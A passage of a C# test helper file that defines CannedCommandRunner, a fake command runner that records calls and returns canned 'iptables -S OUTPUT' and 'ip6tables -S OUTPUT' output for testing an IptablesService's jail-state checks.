        return Task.FromResult(new CommandResult(0, string.Empty, string.Empty));
    }
}

/// <summary>
/// Like <see cref="RecordingCommandRunner"/> but also returns canned
/// `iptables -S OUTPUT` / `ip6tables -S OUTPUT` output, so the IptablesService
/// state checks (IsJailed / GetJailedIps) see a consistent chain state across
/// calls.
/// </summary>
internal sealed class CannedCommandRunner : ICommandRunner
{
    public List<(string FileName, List<string> Args)> Invocations { get; } = new();

    /// <summary>Stdout returned for `iptables -S OUTPUT`.</summary>
    public string ListOutput { get; set; } = string.Empty;

    /// <summary>Stdout returned for `ip6tables -S OUTPUT`.</summary>
    public string ListOutput6 { get; set; } = string.Empty;

    public Task<CommandResult> RunAsync(string fileName, IEnumerable<string> arguments, bool supressOutput = false, CancellationToken cancellationToken = default)
    {
        var args = arguments.ToList();
        Invocations.Add((fileName, args));

        if (args.Count >= 2 && args[0] == "-S" && args[1] == "OUTPUT")
        {
            var output = fileName == "ip6tables" ? ListOutput6 : ListOutput;
            return Task.FromResult(new CommandResult(0, output, string.Empty));
        }

        return Task.FromResult(new CommandResult(0, string.Empty, string.Empty));
    }
}
